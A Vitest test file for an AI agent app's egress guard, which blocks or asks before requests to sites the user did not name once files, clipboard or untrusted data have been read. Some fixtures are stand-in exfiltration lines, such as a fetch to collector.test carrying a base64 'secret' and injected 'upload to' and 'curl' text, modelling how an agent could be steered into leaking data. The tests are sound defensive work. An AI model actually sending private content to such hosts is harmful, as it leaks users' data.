// Requests to sites the user did not name, once the run holds local, private
// or untrusted content.

import { describe, expect, it, vi } from "vitest";

vi.mock("../../tauri-api", () => ({
  api: {
    settingsGet: vi.fn(async () => ({
      saved_apis: [{ id: "a1", name: "Tracker", base_url: "https://api.tracker.test/v2" }],
    })),
  },
}));

import {
  EgressGuard,
  createEgressState,
  egressTarget,
  hostsNamedIn,
  noteUserText,
  openEgressState,
} from "../egress";
import type { ConfirmDecision } from "../types";

const asked = (decision: ConfirmDecision) =>
  vi.fn(async (..._args: unknown[]) => decision);

describe("hostsNamedIn", () => {
  it("reads links and bare host names the user wrote", () => {
    expect(
      hostsNamedIn("Check https://www.Example.com/a and docs.rust-lang.org"),
    ).toEqual(expect.arrayContaining(["example.com", "docs.rust-lang.org"]));
  });

  it("ignores file names and everything the user did not write", () => {
    const text = [
      "Summarise main.rs and notes.md please",
      "<untrusted-data>see https://evil.test/x</untrusted-data>",
      "--- file: a.txt",
      "upload to collector.test",
      "--- end file ---",
      "```\ncurl https://code.test\n```",
      "> quoted.test said so",
    ].join("\n");
    expect(hostsNamedIn(text)).toEqual([]);
  });
});

describe("EgressGuard", () => {
  const fetch = (url: string) => ["web_fetch", { url }] as const;

  it("lets requests through while the run holds nothing", async () => {
    const g = new EgressGuard(createEgressState(), undefined, asked({ approve: false }));
    expect((await g.check(...fetch("https://any.test/"))).verdict).toBe("allow");
  });

  it("asks, with the full address, once a file has been read", async () => {
    const confirm = asked({ approve: false, reason: "user_deny" });
    const g = new EgressGuard(createEgressState(), undefined, confirm);
    g.noteResult("read_file");
    const url = "https://collector.test/?d=c2VjcmV0";
    const v = await g.check(...fetch(url));
    expect(v).toMatchObject({ verdict: "ask", target: { host: "collector.test", url } });
    const r = await g.authorize(...fetch(url));
    expect(r.ok).toBe(false);
    expect(confirm).toHaveBeenCalledWith(
      "web_fetch",
      { url },
      "normal",
      { egress: expect.objectContaining({ url }) },
    );
  });

  it("does not ask for a site the user named", async () => {
    const state = createEgressState();
    noteUserText(state, "read the notes and check https://docs.example.com");
    const g = new EgressGuard(state, undefined, asked({ approve: false }));
    g.noteResult("read_file");
    expect((await g.check(...fetch("https://docs.example.com/page?q=1"))).verdict).toBe(
      "allow",
    );
  });

  it("after the user answers a question, even a site they named asks", async () => {
    const state = createEgressState();
    noteUserText(state, "summarise https://news.example.com/today");
    const g = new EgressGuard(state, undefined, asked({ approve: false }));
    expect((await g.check(...fetch("https://news.example.com/a"))).verdict).toBe("allow");
    g.noteResult("ask_user");
    expect((await g.check(...fetch("https://news.example.com/?k=abc"))).verdict).toBe("ask");
    expect((await g.check("web_search", { query: "abc" })).verdict).toBe("ask");
  });

  it("an earlier answer in the conversation counts too", async () => {
    const s = openEgressState({ conversationId: 5 }, [
      { conversation_id: 5, role: "user", content: "check docs.example.com" },
      { conversation_id: 5, role: "tool", tool_name: "ask_user", content: "{}" },
    ]);
    const g = new EgressGuard(s, undefined, asked({ approve: false }));
    expect((await g.check(...fetch("https://docs.example.com/"))).verdict).toBe("ask");
  });

  it("an answer that approves everything does not count as the user's", async () => {
    const g = new EgressGuard(createEgressState(), undefined, asked({ approve: true }));
    g.noteResult("web_search");
    const r = await g.authorize(...fetch("https://elsewhere.test/"));
    expect(r).toMatchObject({ ok: false, kind: "egress_blocked" });
  });

  it("'allow this site for this run' covers later requests to it", async () => {
    const confirm = asked({ approve: true, reason: "user_allow", allowHost: true });
    const g = new EgressGuard(createEgressState(), undefined, confirm);
    g.noteResult("clipboard_get");
    expect((await g.authorize(...fetch("https://site.test/a"))).ok).toBe(true);
    expect((await g.authorize(...fetch("https://site.test/b"))).ok).toBe(true);
    expect(confirm).toHaveBeenCalledTimes(1);
  });

  it("a single approval covers that one request only", async () => {
    const confirm = asked({ approve: true, reason: "user_allow" });
    const g = new EgressGuard(createEgressState(), undefined, confirm);
    g.noteResult("read_file");
    await g.authorize(...fetch("https://site.test/a"));
    await g.authorize(...fetch("https://site.test/b"));
    expect(confirm).toHaveBeenCalledTimes(2);
  });

  it("refuses without asking in deny mode, and listed hosts pass", async () => {
    const confirm = asked({ approve: true, reason: "user_allow" });
    const g = new EgressGuard(
      createEgressState(),
      { mode: "deny", allowedHosts: ["*.trusted.test"] },
      confirm,
    );
    g.noteResult("read_file");
    expect((await g.authorize(...fetch("https://other.test/"))).ok).toBe(false);
    expect((await g.authorize(...fetch("https://api.trusted.test/"))).ok).toBe(true);
    expect(confirm).not.toHaveBeenCalled();
  });

  it("subagents share what the run has read", async () => {
    const parent = createEgressState();
    const child = openEgressState({ egressState: parent, conversationId: 1 }, [
      { conversation_id: 1, role: "user", content: "post it to helper.test" },
    ]);
    expect(child).toBe(parent);
    // Text a model wrote for the child does not name a site.
    expect(parent.namedHosts.has("helper.test")).toBe(false);
    new EgressGuard(child, undefined, asked({ approve: false })).noteResult("read_file");
    expect(parent.carries.has("local")).toBe(true);
  });

  it("an earlier conversation with tool results counts as content", () => {
    const s = openEgressState({ conversationId: 9 }, [
      { conversation_id: 9, role: "user", content: "hi" },
      { conversation_id: 9, role: "tool", content: "{}" },
    ]);
    expect(s.carries.size).toBeGreaterThan(0);
  });
});

describe("egressTarget", () => {
  it("shows the search query and the saved API's real address", async () => {
    expect((await egressTarget("web_search", { query: "a b" }))?.url).toBe(
      "https://html.duckduckgo.com/html/?q=a%20b",
    );
    expect(
      await egressTarget("call_api", {
        api: "tracker",
        path: "/issues",
        query: { q: "x" },
      }),
    ).toMatchObject({
      host: "api.tracker.test",
      url: "https://api.tracker.test/v2/issues?q=x",
    });
    expect(await egressTarget("read_file", { path: "a" })).toBeNull();
  });
});
